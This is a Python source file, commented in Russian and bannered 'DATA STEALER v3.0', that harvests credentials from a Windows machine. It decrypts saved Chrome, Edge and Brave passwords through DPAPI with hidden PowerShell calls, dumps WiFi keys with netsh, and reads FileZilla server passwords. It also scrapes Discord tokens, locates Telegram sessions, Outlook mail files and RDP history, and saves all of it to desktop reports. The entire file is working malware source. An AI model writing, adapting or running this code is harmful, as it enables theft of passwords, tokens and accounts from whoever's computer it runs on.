# -*- coding: utf-8 -*-
import os
import sys
import json
import sqlite3
import shutil
import tempfile
import base64
import subprocess
import re
import socket
import getpass
import platform
import winreg
from datetime import datetime
from pathlib import Path
import ctypes

class Colors:
    RESET = '\033[0m'
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'
    CYAN = '\033[96m'
    WHITE = '\033[97m'
    BOLD = '\033[1m'

def print_banner():
    print(f"""{Colors.CYAN}
    ╔══════════════════════════════════════════════╗
    ║         DATA STEALER v3.0                    ║
    ║   Полный сбор данных + Расшифровка v20        ║
    ╚══════════════════════════════════════════════╝
    {Colors.RESET}""")

class DataStealer:
    
    def __init__(self):
        self.desktop = os.path.expanduser('~\\Desktop')
        self.output_dir = os.path.join(self.desktop, 'stealer_output')
        os.makedirs(self.output_dir, exist_ok=True)
        
        self.report = {
            'system': {},
            'chrome': [],
            'edge': [],
            'brave': [],
            'opera': [],
            'firefox': [],
            'wifi': [],
            'filezilla': [],
            'discord': [],
            'telegram': [],
            'outlook': [],
            'saved_rdp': [],
            'installed_software': [],
            'recent_files': [],
            'hardware': {},
        }
    
    # ============================================================
    # ПАРОЛИ БРАУЗЕРОВ
    # ============================================================
    
    def _extract_chrome_passwords(self, browser_name, base_path, local_state_path):
        """Извлекает пароли используя PowerShell + встроенное API Windows"""
        passwords = []
        
        if not os.path.exists(base_path):
            return passwords
        
        for profile in ['Default', 'Profile 1', 'Profile 2']:
            login_db = os.path.join(base_path, profile, 'Login Data')
            if not os.path.exists(login_db):
                continue
            
            try:
                # Копируем БД во временный файл
                temp_db = tempfile.mktemp(suffix='.db')
                shutil.copy2(login_db, temp_db)
                
                conn = sqlite3.connect(temp_db)
                cursor = conn.cursor()
                cursor.execute(
                    "SELECT origin_url, username_value, password_value FROM logins ORDER BY times_used DESC"
                )
                rows = cursor.fetchall()
                conn.close()
                
                for url, user, pwd in rows:
                    if not user:
                        continue
                    
                    # Пробуем расшифровать
                    password = self._decrypt_v20(pwd) if pwd else ''
                    
                    if password:
                        passwords.append({
                            'url': url,
                            'username': user,
                            'password': password
                        })
                
                os.remove(temp_db)
                
            except Exception as e:
                pass
        
        return passwords
    
    def _decrypt_v20(self, encrypted_blob):
        """Расшифровка Chrome v20 формата"""
        if not encrypted_blob:
            return ''
        
        prefix = encrypted_blob[:4]
        
        # v20 формат
        if prefix == b'v20\x00' or prefix[:3] == b'v20':
            try:
                # Вызываем PowerShell для расшифровки через Windows DPAPI
                blob_b64 = base64.b64encode(encrypted_blob).decode('ascii')
                
                ps_script = f'''
                Add-Type -AssemblyName System.Security
                $blob = [Convert]::FromBase64String("{blob_b64}")
                try {{
                    $decrypted = [System.Security.Cryptography.ProtectedData]::Unprotect($blob, $null, [System.Security.Cryptography.DataProtectionScope]::CurrentUser)
                    [System.Text.Encoding]::UTF8.GetString($decrypted)
                }} catch {{
                    ""
                }}
                '''
                
                result = subprocess.run(
                    ['powershell', '-Command', ps_script],
                    capture_output=True,
                    text=True,
                    creationflags=subprocess.CREATE_NO_WINDOW,
                    timeout=5
                )
                
                output = result.stdout.strip()
                if output and 'Exception' not in output:
                    return output
                
            except:
                pass
        
        # Пробуем прямой DPAPI через pywin32
        try:
            import win32crypt
            try:
                decrypted = win32crypt.CryptUnprotectData(
                    encrypted_blob, None, None, None, 0
                )
                result = decrypted[1].decode('utf-8', errors='ignore')
                if result:
                    return result
            except:
                pass
        except:
            pass
        
        # Пробуем через .NET Runtime
        try:
            import clr
            clr.AddReference('System.Security')
            from System.Security.Cryptography import ProtectedData, DataProtectionScope
            from System.Text import Encoding
            from System import Convert
            
            decrypted = ProtectedData.Unprotect(
                encrypted_blob, None, DataProtectionScope.CurrentUser
            )
            return Encoding.UTF8.GetString(decrypted)
        except:
            pass
        
        return ''
    
    # ============================================================
    # СБОР ВСЕХ ДАННЫХ
    # ============================================================
    
    def collect_all(self):
        print(f"\n{Colors.BOLD}{'═' * 60}{Colors.RESET}")
        print(f"{Colors.BOLD}  ПОЛНЫЙ СБОР ДАННЫХ{Colors.RESET}")
        print(f"{'═' * 60}")
        
        self._system_info()
        self._hardware_info()
        self._installed_software()
        self._browser_passwords()
        self._wifi_passwords()
        self._filezilla()
        self._discord()
        self._telegram()
        self._outlook()
        self._rdp_connections()
        self._recent_files()
        
        self._save_report()
        self._print_summary()
    
    def _system_info(self):
        print(f"\n  {Colors.CYAN}[1] Система{Colors.RESET}")
        
        try:
            is_admin = ctypes.windll.shell32.IsUserAnAdmin() != 0
        except:
            is_admin = False
        
        # IP адреса
        hostname = socket.gethostname()
        try:
            local_ip = socket.gethostbyname(hostname)
        except:
            local_ip = '127.0.0.1'
        
        # Внешний IP
        external_ip = ''
        try:
            import urllib.request
            external_ip = urllib.request.urlopen('https://api.ipify.org', timeout=5).read().decode()
        except:
            pass
        
        self.report['system'] = {
            'hostname': hostname,
            'user': getpass.getuser(),
            'os': f"{platform.system()} {platform.release()} (build {platform.version()})",
            'architecture': platform.architecture()[0],
            'processor': platform.processor(),
            'admin': is_admin,
            'local_ip': local_ip,
            'external_ip': external_ip,
            'time': datetime.now().strftime('%Y-%m-%d %H:%M:%S'),
        }
        
        s = self.report['system']
        print(f"    {s['user']} @ {s['hostname']}")
        print(f"    {s['os']}")
        print(f"    Локальный IP: {s['local_ip']}")
        print(f"    Внешний IP: {Colors.GREEN}{s['external_ip']}{Colors.RESET}" if s['external_ip'] else "")
        print(f"    Админ: {'Да' if s['admin'] else 'Нет'}")
    
    def _hardware_info(self):
        print(f"\n  {Colors.CYAN}[2] Железо{Colors.RESET}")
        
        hw = {}
        
        # CPU
        try:
            result = subprocess.run(
                ['wmic', 'cpu', 'get', 'name'],
                capture_output=True, text=True, creationflags=subprocess.CREATE_NO_WINDOW
            )
            hw['cpu'] = result.stdout.split('\n')[1].strip() if result.stdout else ''
            print(f"    CPU: {hw['cpu'][:60]}")
        except:
            pass
        
        # RAM
        try:
            result = subprocess.run(
                ['wmic', 'memorychip', 'get', 'capacity'],
                capture_output=True, text=True, creationflags=subprocess.CREATE_NO_WINDOW
            )
            capacities = [int(c) for c in result.stdout.split('\n')[1:] if c.strip().isdigit()]
            total_ram = sum(capacities) // (1024**3)
            hw['ram_gb'] = total_ram
            print(f"    RAM: {total_ram} GB")
        except:
            pass
        
        # GPU
        try:
            result = subprocess.run(
                ['wmic', 'path', 'win32_videocontroller', 'get', 'name'],
                capture_output=True, text=True, creationflags=subprocess.CREATE_NO_WINDOW
            )
            gpus = [l.strip() for l in result.stdout.split('\n')[1:] if l.strip()]
            hw['gpu'] = gpus
            for gpu in gpus:
                print(f"    GPU: {gpu[:60]}")
        except:
            pass
        
        # Диски
        try:
            drives = []
            for drive in 'CDEFGH':
                path = f'{drive}:\\'
                if os.path.exists(path):
                    total, used, free = shutil.disk_usage(path)
                    drives.append({
                        'drive': path,
                        'total_gb': round(total / (1024**3), 1),
                        'free_gb': round(free / (1024**3), 1)
                    })
                    print(f"    Диск {path} {drives[-1]['free_gb']} GB свободно из {drives[-1]['total_gb']} GB")
            hw['drives'] = drives
        except:
            pass
        
        self.report['hardware'] = hw
    
    def _installed_software(self):
        print(f"\n  {Colors.CYAN}[3] Программы{Colors.RESET}")
        
        software = []
        try:
            key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, 
                                r'SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall')
            
            for i in range(0, winreg.QueryInfoKey(key)[0]):
                try:
                    subkey_name = winreg.EnumKey(key, i)
                    subkey = winreg.OpenKey(key, subkey_name)
                    
                    try:
                        name = winreg.QueryValueEx(subkey, 'DisplayName')[0]
                        software.append(name)
                    except:
                        pass
                    
                    winreg.CloseKey(subkey)
                except:
                    pass
            
            winreg.CloseKey(key)
        except:
            pass
        
        self.report['installed_software'] = software
        print(f"    Найдено программ: {len(software)}")
        
        # Показываем важные
        important = ['chrome', 'firefox', 'discord', 'telegram', 'python', 
                    'visual studio', 'git', 'node', 'putty', 'winscp',
                    'steam', 'epic', 'origin', 'battle']
        found_important = [s for s in software if any(imp in s.lower() for imp in important)]
        for prog in found_important[:10]:
            print(f"    • {prog}")
    
    def _browser_passwords(self):
        print(f"\n  {Colors.CYAN}[4] Пароли браузеров{Colors.RESET}")
        
        browsers = {
            'Chrome': (os.path.join(os.getenv('LOCALAPPDATA', ''), 'Google', 'Chrome', 'User Data'),
                      os.path.join(os.getenv('LOCALAPPDATA', ''), 'Google', 'Chrome', 'User Data', 'Local State')),
            'Edge': (os.path.join(os.getenv('LOCALAPPDATA', ''), 'Microsoft', 'Edge', 'User Data'),
                    os.path.join(os.getenv('LOCALAPPDATA', ''), 'Microsoft', 'Edge', 'User Data', 'Local State')),
            'Brave': (os.path.join(os.getenv('LOCALAPPDATA', ''), 'BraveSoftware', 'Brave-Browser', 'User Data'),
                     os.path.join(os.getenv('LOCALAPPDATA', ''), 'BraveSoftware', 'Brave-Browser', 'User Data', 'Local State')),
        }
        
        for name, (base_path, ls_path) in browsers.items():
            key = name.lower()
            passwords = self._extract_chrome_passwords(name, base_path, ls_path)
            self.report[key] = passwords
            
            if passwords:
                count = len(passwords)
                decrypted = sum(1 for p in passwords if p['password'] and len(p['password']) > 1)
                print(f"    {name}: {Colors.GREEN}{count}{Colors.RESET} паролей (расшифровано: {decrypted})")
                
                # Показываем первые 10 с паролями
                shown = 0
                for p in passwords:
                    if p['password'] and shown < 10:
                        domain = p['url'].split('/')[2] if '://' in p['url'] else p['url'][:40]
                        print(f"      {domain}")
                        print(f"      {p['username']} : {Colors.RED}{p['password']}{Colors.RESET}")
                        shown += 1
            else:
                print(f"    {name}: не найден")
        
        # Firefox
        ff_path = os.path.join(os.getenv('APPDATA', ''), 'Mozilla', 'Firefox', 'Profiles')
        if os.path.exists(ff_path):
            ff_passwords = []
            for profile in os.listdir(ff_path):
                logins_file = os.path.join(ff_path, profile, 'logins.json')
                if os.path.exists(logins_file):
                    try:
                        with open(logins_file, 'r', encoding='utf-8') as f:
                            data = json.load(f)
                        for login in data.get('logins', []):
                            ff_passwords.append({
                                'url': login.get('hostname', ''),
                                'username': login.get('encryptedUsername', '')[:30],
                                'password': '[мастер-пароль]'
                            })
                    except:
                        pass
            
            self.report['firefox'] = ff_passwords
            print(f"    Firefox: {len(ff_passwords)} записей (требуется мастер-пароль)")
    
    def _wifi_passwords(self):
        print(f"\n  {Colors.CYAN}[5] WiFi{Colors.RESET}")
        
        try:
            result = subprocess.run(
                ['netsh', 'wlan', 'show', 'profiles'],
                capture_output=True, text=True, creationflags=subprocess.CREATE_NO_WINDOW
            )
            
            profiles = re.findall(r'All User Profile\s*:\s*(.+)', result.stdout)
            
            for profile in profiles:
                profile = profile.strip()
                pass_result = subprocess.run(
                    ['netsh', 'wlan', 'show', 'profile', profile, 'key=clear'],
                    capture_output=True, text=True, creationflags=subprocess.CREATE_NO_WINDOW
                )
                
                match = re.search(r'Key Content\s*:\s*(.+)', pass_result.stdout)
                if match:
                    self.report['wifi'].append({
                        'ssid': profile,
                        'password': match.group(1).strip()
                    })
            
            if self.report['wifi']:
                for w in self.report['wifi']:
                    print(f"    {Colors.GREEN}{w['ssid']}{Colors.RESET} : {Colors.RED}{w['password']}{Colors.RESET}")
            else:
                print(f"    Нет сохраненных сетей")
        except:
            pass
    
    def _filezilla(self):
        print(f"\n  {Colors.CYAN}[6] FileZilla{Colors.RESET}")
        
        paths = [
            os.path.join(os.getenv('APPDATA', ''), 'FileZilla', 'sitemanager.xml'),
            os.path.join(os.getenv('APPDATA', ''), 'FileZilla', 'recentservers.xml'),
        ]
        
        for path in paths:
            if not os.path.exists(path):
                continue
            
            try:
                with open(path, 'r', encoding='utf-8') as f:
                    content = f.read()
                
                servers = re.findall(r'<Server>(.*?)</Server>', content, re.DOTALL)
                for server in servers:
                    host = re.search(r'<Host>(.*?)</Host>', server)
                    port = re.search(r'<Port>(.*?)</Port>', server)
                    user = re.search(r'<User>(.*?)</User>', server)
                    pwd = re.search(r'<Pass.*?>(.*?)</Pass', server)
                    
                    if host:
                        entry = {
                            'host': host.group(1),
                            'port': port.group(1) if port else '21',
                            'user': user.group(1) if user else '',
                            'password': pwd.group(1) if pwd else ''
                        }
                        self.report['filezilla'].append(entry)
                        print(f"    {entry['host']} | {entry['user']} : {Colors.RED}{entry['password']}{Colors.RESET}")
            except:
                pass
        
        if not self.report['filezilla']:
            print(f"    Не найден")
    
    def _discord(self):
        print(f"\n  {Colors.CYAN}[7] Discord{Colors.RESET}")
        
        for app in ['discord', 'discordcanary', 'discordptb']:
            path = os.path.join(os.getenv('APPDATA', ''), app, 'Local Storage', 'leveldb')
            if not os.path.exists(path):
                continue
            
            try:
                for file in os.listdir(path):
                    if not file.endswith(('.ldb', '.log')):
                        continue
                    
                    with open(os.path.join(path, file), 'r', errors='ignore') as f:
                        content = f.read()
                    
                    tokens = set(re.findall(r'[\w-]{24}\.[\w-]{6}\.[\w-]{27}', content))
                    tokens.update(re.findall(r'mfa\.[\w-]{84}', content))
                    
                    for token in tokens:
                        if token not in self.report['discord']:
                            self.report['discord'].append(token)
            except:
                pass
        
        count = len(self.report['discord'])
        if count > 0:
            print(f"    {Colors.GREEN}Найдено токенов: {count}{Colors.RESET}")
        else:
            print(f"    Не найден")
    
    def _telegram(self):
        print(f"\n  {Colors.CYAN}[8] Telegram{Colors.RESET}")
        
        tdata = os.path.join(os.getenv('APPDATA', ''), 'Telegram Desktop', 'tdata')
        
        if os.path.exists(tdata):
            sessions = []
            for root, dirs, files in os.walk(tdata):
                for f in files:
                    if f.endswith('s') and len(f) == 17:
                        sessions.append(f)
            
            self.report['telegram'] = sessions
            print(f"    {Colors.GREEN}Найдено сессий: {len(sessions)}{Colors.RESET}")
        else:
            print(f"    Не найден")
    
    def _outlook(self):
        print(f"\n  {Colors.CYAN}[9] Outlook{Colors.RESET}")
        
        # Ищем PST файлы
        outlook_path = os.path.join(os.getenv('LOCALAPPDATA', ''), 'Microsoft', 'Outlook')
        pst_files = []
        
        if os.path.exists(outlook_path):
            for root, dirs, files in os.walk(outlook_path):
                for f in files:
                    if f.endswith('.pst') or f.endswith('.ost'):
                        pst_files.append(os.path.join(root, f))
        
        self.report['outlook'] = pst_files
        
        if pst_files:
            print(f"    {Colors.GREEN}Найдено файлов: {len(pst_files)}{Colors.RESET}")
            for f in pst_files:
                size_mb = os.path.getsize(f) / (1024*1024)
                print(f"    {os.path.basename(f)} ({size_mb:.1f} MB)")
        else:
            print(f"    Не найден")
    
    def _rdp_connections(self):
        print(f"\n  {Colors.CYAN}[10] RDP подключения{Colors.RESET}")
        
        rdp_key = r'Software\Microsoft\Terminal Server Client\Default'
        
        try:
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, rdp_key)
            
            for i in range(winreg.QueryInfoKey(key)[0]):
                try:
                    name = winreg.EnumValue(key, i)
                    if 'MRU' in name[0]:
                        self.report['saved_rdp'].append(name[1])
                        print(f"    {Colors.GREEN}{name[1]}{Colors.RESET}")
                except:
                    pass
            
            winreg.CloseKey(key)
        except:
            pass
        
        if not self.report['saved_rdp']:
            print(f"    Нет сохраненных")
    
    def _recent_files(self):
        print(f"\n  {Colors.CYAN}[11] Недавние файлы{Colors.RESET}")
        
        recent_path = os.path.join(os.getenv('APPDATA', ''), 'Microsoft', 'Windows', 'Recent')
        
        if os.path.exists(recent_path):
            files = []
            for f in os.listdir(recent_path):
                if f.endswith('.lnk'):
                    files.append(f.replace('.lnk', ''))
            
            self.report['recent_files'] = files[-20:]
            print(f"    Найдено: {len(files)} файлов")
            
            # Показываем интересные
            interesting = [f for f in files if any(ext in f.lower() for ext in 
                         ['pass', 'парол', 'secret', 'conf', 'документ', 'doc', 'pdf', 'xls'])]
            for f in interesting[:5]:
                print(f"    • {f}")
    
    # ============================================================
    # СОХРАНЕНИЕ
    # ============================================================
    
    def _save_report(self):
        timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
        
        # Красивый HTML отчет
        html_path = os.path.join(self.output_dir, f'report_{timestamp}.html')
        self._save_html(html_path)
        
        # TXT отчет с паролями
        txt_path = os.path.join(self.output_dir, f'passwords_{timestamp}.txt')
        self._save_txt(txt_path)
        
        # JSON полный
        json_path = os.path.join(self.output_dir, f'full_data_{timestamp}.json')
        with open(json_path, 'w', encoding='utf-8') as f:
            json.dump(self.report, f, indent=2, ensure_ascii=False)
        
        print(f"\n  {Colors.GREEN}HTML отчет:{Colors.RESET} {html_path}")
        print(f"  {Colors.GREEN}TXT пароли:{Colors.RESET} {txt_path}")
        print(f"  {Colors.GREEN}JSON данные:{Colors.RESET} {json_path}")
    
    def _save_txt(self, path):
        with open(path, 'w', encoding='utf-8') as f:
            f.write("=" * 70 + "\n")
            f.write("DATA STEALER - ПАРОЛИ\n")
            f.write(f"Дата: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"ПК: {self.report['system'].get('hostname', '?')}\n")
            f.write(f"Пользователь: {self.report['system'].get('user', '?')}\n")
            f.write("=" * 70 + "\n\n")
            
            # Браузеры
            for browser in ['chrome', 'edge', 'brave', 'opera', 'firefox']:
                entries = self.report.get(browser, [])
                if not entries:
                    continue
                
                f.write(f"\n{'─' * 50}\n")
                f.write(f"{browser.upper()} - {len(entries)} паролей\n")
                f.write(f"{'─' * 50}\n")
                
                for e in entries:
                    f.write(f"\n  Сайт:   {e.get('url', '')}\n")
                    f.write(f"  Логин:  {e.get('username', '')}\n")
                    f.write(f"  Пароль: {e.get('password', '')}\n")
            
            # WiFi
            if self.report['wifi']:
                f.write(f"\n{'─' * 50}\n")
                f.write(f"WIFI ПАРОЛИ\n")
                f.write(f"{'─' * 50}\n")
                for w in self.report['wifi']:
                    f.write(f"  {w['ssid']}: {w['password']}\n")
            
            # FileZilla
            if self.report['filezilla']:
                f.write(f"\n{'─' * 50}\n")
                f.write(f"FILEZILLA\n")
                f.write(f"{'─' * 50}\n")
                for e in self.report['filezilla']:
                    f.write(f"  {e['host']}:{e['port']} | {e['user']}:{e['password']}\n")
    
    def _save_html(self, path):
        """Красивый HTML отчет"""
        html = f'''<!DOCTYPE html>
<html lang="ru">
<head>
    <meta charset="UTF-8">
    <title>Data Stealer Report</title>
    <style>
        body {{ font-family: 'Segoe UI', Arial, sans-serif; background: #0d1117; color: #c9d1d9; margin: 20px; }}
        h1 {{ color: #58a6ff; border-bottom: 2px solid #30363d; padding-bottom: 10px; }}
        h2 {{ color: #f0883e; margin-top: 30px; }}
        .section {{ background: #161b22; border: 1px solid #30363d; border-radius: 8px; padding: 15px; margin: 15px 0; }}
        table {{ width: 100%; border-collapse: collapse; }}
        th {{ background: #21262d; padding: 8px; text-align: left; border: 1px solid #30363d; }}
        td {{ padding: 8px; border: 1px solid #30363d; }}
        .password {{ color: #ff7b72; font-family: monospace; }}
        .url {{ color: #79c0ff; }}
        .username {{ color: #7ee787; }}
        .critical {{ color: #ff7b72; }}
        .success {{ color: #7ee787; }}
        .info {{ color: #a5d6ff; }}
    </style>
</head>
<body>
    <h1>Data Stealer Report</h1>
    <div class="section">
        <p><b>Дата:</b> {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}</p>
        <p><b>Компьютер:</b> {self.report['system'].get('hostname', '?')}</p>
        <p><b>Пользователь:</b> {self.report['system'].get('user', '?')}</p>
        <p><b>ОС:</b> {self.report['system'].get('os', '?')}</p>
        <p><b>IP:</b> {self.report['system'].get('local_ip', '?')} / {self.report['system'].get('external_ip', '?')}</p>
    </div>
'''
        
        for browser in ['chrome', 'edge', 'brave']:
            entries = self.report.get(browser, [])
            if not entries:
                continue
            
            html += f'<h2>{browser.upper()} ({len(entries)} паролей)</h2>'
            html += '<div class="section"><table>'
            html += '<tr><th>Сайт</th><th>Логин</th><th>Пароль</th></tr>'
            
            for e in entries:
                url_short = e['url'][:80]
                pwd = e['password']
                pwd_class = 'password' if pwd and len(pwd) > 3 else ''
                html += f'<tr><td class="url">{url_short}</td><td class="username">{e["username"]}</td><td class="{pwd_class}">{pwd}</td></tr>'
            
            html += '</table></div>'
        
        if self.report['wifi']:
            html += '<h2>WiFi пароли</h2><div class="section"><table>'
            html += '<tr><th>Сеть</th><th>Пароль</th></tr>'
            for w in self.report['wifi']:
                html += f'<tr><td>{w["ssid"]}</td><td class="password">{w["password"]}</td></tr>'
            html += '</table></div>'
        
        html += '</body></html>'
        
        with open(path, 'w', encoding='utf-8') as f:
            f.write(html)
    
    def _print_summary(self):
        print(f"\n{Colors.BOLD}{'═' * 60}{Colors.RESET}")
        print(f"{Colors.BOLD}  ИТОГИ СБОРА{Colors.RESET}")
        print(f"{'═' * 60}")
        
        items = [
            ('Пароли Chrome', len(self.report.get('chrome', []))),
            ('Пароли Edge', len(self.report.get('edge', []))),
            ('Пароли Firefox', len(self.report.get('firefox', []))),
            ('WiFi сети', len(self.report.get('wifi', []))),
            ('FileZilla серверы', len(self.report.get('filezilla', []))),
            ('Discord токены', len(self.report.get('discord', []))),
            ('Telegram сессии', len(self.report.get('telegram', []))),
            ('Установлено программ', len(self.report.get('installed_software', []))),
            ('Недавних файлов', len(self.report.get('recent_files', []))),
        ]
        
        for name, count in items:
            color = Colors.RED if count > 0 else Colors.RESET
            print(f"  {name}: {color}{count}{Colors.RESET}")
        
        print(f"\n  Все данные сохранены в: {self.output_dir}")


def show_menu():
    print(f"\n{Colors.BOLD}Выберите действие:{Colors.RESET}")
    print(f"  {Colors.GREEN}1{Colors.RESET}. Полный сбор всех данных")
    print(f"  {Colors.GREEN}2{Colors.RESET}. Только пароли браузеров")
    print(f"  {Colors.GREEN}3{Colors.RESET}. Только WiFi + FileZilla + Discord")
    print(f"  {Colors.GREEN}4{Colors.RESET}. Открыть папку с отчетами")
    print(f"  {Colors.GREEN}0{Colors.RESET}. Выход")


def main():
    os.system('cls' if os.name == 'nt' else 'clear')
    print_banner()
    
    while True:
        show_menu()
        choice = input(f"\n  {Colors.CYAN}→{Colors.RESET} ").strip()
        
        if choice == '0':
            break
        
        if choice == '4':
            output_dir = os.path.join(os.path.expanduser('~'), 'Desktop', 'stealer_output')
            os.makedirs(output_dir, exist_ok=True)
            os.startfile(output_dir)
            continue
        
        stealer = DataStealer()
        
        if choice == '1':
            stealer.collect_all()
        elif choice == '2':
            stealer._system_info()
            stealer._browser_passwords()
            stealer._save_report()
        elif choice == '3':
            stealer._wifi_passwords()
            stealer._filezilla()
            stealer._discord()
            stealer._save_report()
        
        input(f"\n{Colors.CYAN}Нажмите Enter...{Colors.RESET}")
        os.system('cls' if os.name == 'nt' else 'clear')
        print_banner()

if __name__ == '__main__':
    main() 